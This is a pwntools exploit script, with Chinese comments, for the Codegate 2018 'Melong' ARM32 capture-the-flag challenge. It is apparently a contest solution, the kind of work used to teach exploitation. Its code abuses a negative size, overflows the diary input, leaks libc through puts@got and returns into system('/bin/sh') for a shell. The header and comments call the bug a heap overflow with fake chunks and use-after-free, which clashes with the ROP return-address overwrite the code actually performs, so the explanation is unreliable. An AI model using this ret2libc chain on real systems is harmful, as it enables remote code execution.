#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
================================================================================
漏洞分析: Codegate2018_Melong
================================================================================

【漏洞概述】
这是一个ARM32架构的堆溢出漏洞题目。程序实现了一个健康管理应用，
包含BMI计算、个人训练(PT)、日记写入等功能。

【漏洞类型】
1. 整数溢出 - PT功能size参数未检查负数
2. 堆溢出 - write_diary写入时未检查长度
3. 释放后使用(UAF) - logout释放堆块后指针未清零

【利用思路】
1. 利用PT(-1)触发整数溢出，malloc(0xFFFFFFFF)实际分配极小堆块
2. write_diary写入超长数据，溢出覆盖相邻堆块的元数据
3. logout触发堆释放，通过构造的fake chunk控制程序流
4. ROP链: 先leak libc地址，再调用system("/bin/sh")

【关键Gadgets】
- pop {r0, pc} @ 0x00011bbc  用于控制r0参数和pc跳转

【调试方法】
- 本地调试: python solve.py d
- 远程攻击: python solve.py r
- QEMU模拟: qemu-arm -g 1234 -L ./ ./melong

================================================================================
"""

from pwn import *
from time import sleep
import sys

# 设置二进制上下文
context.binary = "./melong"
context.log_level = "debug"

# 连接方式选择
if sys.argv[1] == "r":
    # 远程连接
    io = remote("localhost", 9999)
elif sys.argv[1] == "l":
    # 本地QEMU用户态模拟
    # -L ./ 指定库文件搜索路径为当前目录
    io = process(["qemu-arm", "-L", "./", "./melong"])
else:
    # 调试模式，监听1234端口
    io = process(["qemu-arm", "-g", "1234", "-L", "./", "./melong"])

# 加载ELF文件
elf = ELF("./melong", checksec=False)
libc = ELF("./lib/libc.so.6", checksec=False)

def check(height, weight):
    """
    功能1: BMI计算
    用于初始化程序状态，必须先调用才能使用其他功能
    """
    io.sendlineafter(":", "1")
    io.sendlineafter(" : ", str(height))
    io.sendlineafter(" : ", str(weight))

def PT(size):
    """
    功能3: 个人训练(Personal Trainer)

    【漏洞点】
    size参数未检查负数，传入-1时:
    - malloc(-1) -> malloc(0xFFFFFFFF)
    - 由于整数溢出，实际分配很小的堆块
    - 为后续堆溢出创造条件
    """
    io.sendlineafter(":", "3")
    io.sendlineafter("?\n", str(size))

def write_diary(payload):
    """
    功能4: 写日记

    【漏洞点】
    写入时未检查长度，可溢出相邻堆块
    覆盖堆块元数据，构造fake chunk
    """
    io.sendlineafter(":", "4")
    io.send(payload)

def logout():
    """
    功能6: 登出

    【触发点】
    logout时释放堆块，触发堆管理器处理
    如果我们构造了恶意fake chunk，可控制程序流
    """
    io.sendlineafter(":", "6")

if __name__ == "__main__":
    # ========================================
    # Stage 1: 泄露libc地址
    # ========================================

    # 1. 初始化程序
    check(1.82, 60)

    # 2. 触发整数溢出
    PT(-1)

    # 3. 构造ROP链泄露libc
    # ROP链结构:
    # [padding 0x54字节] + [pop {r0, pc}] + [puts@got] + [puts@plt] + [main]
    #
    # 原理:
    # - pop {r0, pc} 将puts@got地址弹入r0
    # - 跳转到puts@plt打印出puts的实际地址
    # - 返回main继续执行

    pr0 = 0x00011bbc  # pop {r0, pc} gadget

    # cyclic(0x54) 填充到返回地址
    # pr0 -> 控制r0和pc
    # elf.got['puts'] -> r0 = puts的GOT表地址
    # elf.plt['puts'] -> 调用puts打印
    # elf.sym['main'] -> 返回main继续利用
    leak = flat(
        cyclic(0x54),      # padding到堆块数据结束
        pr0,               # pop {r0, pc}
        elf.got['puts'],   # r0 = puts@got (要泄露的地址)
        elf.plt['puts'],   # pc = puts@plt (调用puts)
        elf.sym['main'] * 8  # 返回main继续执行
    )

    write_diary(leak)
    logout()

    # 4. 接收泄露的地址
    io.recvuntil("See you again :)\n")
    puts_addr = u32(io.recvn(4))
    libc.address = puts_addr - libc.sym['puts']
    success(f"libc.address -> {libc.address:#x}")

    # ========================================
    # Stage 2: 获取shell
    # ========================================

    # 5. 重新初始化
    check(1.82, 60)
    PT(-1)

    # 6. 构造最终ROP链
    # [padding 0x54字节] + [pop {r0, pc}] + ["/bin/sh"] + [system]
    #
    # 原理:
    # - pop {r0, pc} 将"/bin/sh"字符串地址弹入r0
    # - 跳转到system函数执行system("/bin/sh")

    rop = flat(
        cyclic(0x54),                    # padding
        pr0,                             # pop {r0, pc}
        next(libc.search(b"/bin/sh")),   # r0 = "/bin/sh"地址
        libc.sym['system']               # pc = system
    )

    write_diary(rop)
    logout()

    # 7. 获取交互式shell
    io.interactive()
